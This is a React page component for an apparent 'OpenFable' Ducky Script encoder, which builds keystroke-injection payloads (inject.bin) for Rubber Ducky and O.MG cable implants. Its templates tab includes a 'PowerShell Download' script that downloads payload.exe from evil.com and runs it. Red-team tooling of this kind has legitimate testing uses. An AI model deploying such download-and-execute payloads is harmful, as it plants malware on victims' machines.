"use client";

import * as React from "react";

import { Keyboard, Download, Save, Play, AlertTriangle } from "lucide-react";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Badge } from "@/components/ui/badge";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Separator } from "@/components/ui/separator";
import { Switch } from "@/components/ui/switch";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { Textarea } from "@/components/ui/textarea";
import { api } from "@/lib/api";

export default function DuckyPage() {
  const [script, setScript] = React.useState(
    `REM OpenFable Ducky Script Example
REM Target: Windows 10/11
DELAY 3000
GUI r
DELAY 500
STRING cmd
DELAY 500
ENTER
DELAY 1000
STRING whoami
ENTER
DELAY 500
STRING exit
ENTER`
  );
  const [encoded, setEncoded] = React.useState("");
  const [loading, setLoading] = React.useState(false);
  const [downloadUrl, setDownloadUrl] = React.useState<string | null>(null);

  const handleEncode = async () => {
    setLoading(true);
    try {
      const resp = await api.post("/api/skills/ducky-script/encode", { script });
      setEncoded(resp.data.binary || "");
      setDownloadUrl(resp.data.download_url || null);
    } catch (err) {
      console.error("Failed to encode", err);
    } finally {
      setLoading(false);
    }
  };

  const handleDownload = () => {
    if (downloadUrl) {
      const a = document.createElement("a");
      a.href = downloadUrl;
      a.download = "inject.bin";
      a.click();
    }
  };

  return (
    <div className="space-y-6">
      <div className="flex flex-col lg:flex-row lg:items-start justify-between gap-4 border-b border-border pb-4">
        <div>
          <h1 className="text-2xl font-bold tracking-tight">Ducky Script Encoder</h1>
          <p className="text-muted-foreground">
            Encode Ducky Script for Hak5 Rubber Ducky and O.MG cable implants
          </p>
        </div>
        <Badge variant="default">HID Injection</Badge>
      </div>

      <Tabs defaultValue="encoder" className="w-full">
        <TabsList className="[&_[role=tab]]:border-b-[2px]">
          <TabsTrigger value="encoder">Encoder</TabsTrigger>
          <TabsTrigger value="templates">Templates</TabsTrigger>
          <TabsTrigger value="config">Configuration</TabsTrigger>
        </TabsList>

        <TabsContent value="encoder" className="mt-6">
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Keyboard className="h-4 w-4" /> Ducky Script Source
                </CardTitle>
              </CardHeader>
              <CardContent>
                <Textarea
                  className="h-[400px] font-mono text-sm"
                  value={script}
                  onChange={(e) => setScript(e.target.value)}
                  placeholder="REM My Ducky Script\nDELAY 3000\nGUI r\nDELAY 500\nSTRING cmd\nENTER"
                />
              </CardContent>
            </Card>
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Download className="h-4 w-4" /> Binary Output (inject.bin)
                </CardTitle>
              </CardHeader>
              <CardContent className="space-y-4">
                <div className="flex flex-col gap-3">
                  <div className="flex flex-col gap-2">
                    <Label>Encoded Output</Label>
                    <Textarea
                      className="h-48 font-mono text-xs text-muted-foreground bg-muted"
                      value={encoded}
                      readOnly
                    />
                  </div>
                  <div className="flex gap-2">
                    <Button
                      onClick={handleEncode}
                      disabled={loading}
                      className="w-full"
                    >
                      {loading ? "Encoding..." : "Encode to inject.bin"}
                    </Button>
                    <Button
                      onClick={handleDownload}
                      disabled={!downloadUrl}
                      variant="outline"
                      className="w-full"
                    >
                      Download inject.bin
                    </Button>
                  </div>
                  {downloadUrl && (
                    <div className="p-3 bg-green-50 border border-green-100 rounded-md">
                      <p className="text-sm text-green-800">
                        ✓ Binary encoded and ready for download
                      </p>
                    </div>
                  )}
                </div>
              </CardContent>
            </Card>
          </div>
        </TabsContent>

        <TabsContent value="templates" className="mt-6">
          <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
            <Card>
              <CardHeader>
                <CardTitle>Windows CMD</CardTitle>
                <CardDescription>Open command prompt and run whoami</CardDescription>
              </CardHeader>
              <CardContent>
                <Textarea className="h-64 font-mono text-xs" readOnly>
REM Windows CMD Example
DELAY 3000
GUI r
DELAY 500
STRING cmd
DELAY 500
ENTER
DELAY 1000
STRING whoami
ENTER
DELAY 500
STRING exit
ENTER
                </Textarea>
                <Button size="sm" className="w-full">Load Template</Button>
              </CardContent>
            </Card>
            <Card>
              <CardHeader>
                <CardTitle>PowerShell Download</CardTitle>
                <CardDescription>Download and execute payload via PowerShell</CardDescription>
              </CardHeader>
              <CardContent>
                <Textarea className="h-64 font-mono text-xs" readOnly>
REM PowerShell Download Example
DELAY 3000
GUI r
DELAY 500
STRING powershell
DELAY 500
ENTER
DELAY 1000
STRING $client = New-Object System.Net.WebClient
ENTER
DELAY 500
STRING $client.DownloadFile('http://evil.com/payload.exe', 'C:\\Users\\Public\\payload.exe')
ENTER
DELAY 500
STRING Start-Process 'C:\\Users\\Public\\payload.exe'
ENTER
                </Textarea>
                <Button size="sm" className="w-full">Load Template</Button>
              </CardContent>
            </Card>
          </div>
        </TabsContent>

        <TabsContent value="config" className="mt-6">
          <Card>
            <CardHeader>
              <CardTitle>Ducky Encoder Configuration</CardTitle>
            </CardHeader>
            <CardContent className="space-y-4">
              <div className="flex items-center justify-between p-3 border rounded-lg">
                <div>
                  <Label>Keyboard Layout</Label>
                  <p className="text-xs text-muted-foreground">Target keyboard layout</p>
                </div>
                <select className="border border-input bg-background rounded-md px-3 py-2 text-sm">
                  <option>US English</option>
                  <option>UK English</option>
                  <option>German</option>
                  <option>French</option>
                  <option>Spanish</option>
                </select>
              </div>
              <div className="flex items-center justify-between p-3 border rounded-lg">
                <div>
                  <Label>Output Format</Label>
                  <p className="text-xs text-muted-foreground">Binary format for implant</p>
                </div>
                <select className="border border-input bg-background rounded-md px-3 py-2 text-sm">
                  <option>inject.bin (Rubber Ducky)</option>
                  <option>inject.bin (O.MG Cable)</option>
                  <option>raw.bin</option>
                </select>
              </div>
              <div className="flex items-center justify-between p-3 border rounded-lg">
                <div>
                  <Label>Require Consensus</Label>
                  <p className="text-xs text-muted-foreground">Byzantine fault-tolerant approval</p>
                </div>
                <Switch defaultChecked />
              </div>
            </CardContent>
          </Card>
        </TabsContent>
      </Tabs>
    </div>
  );
}
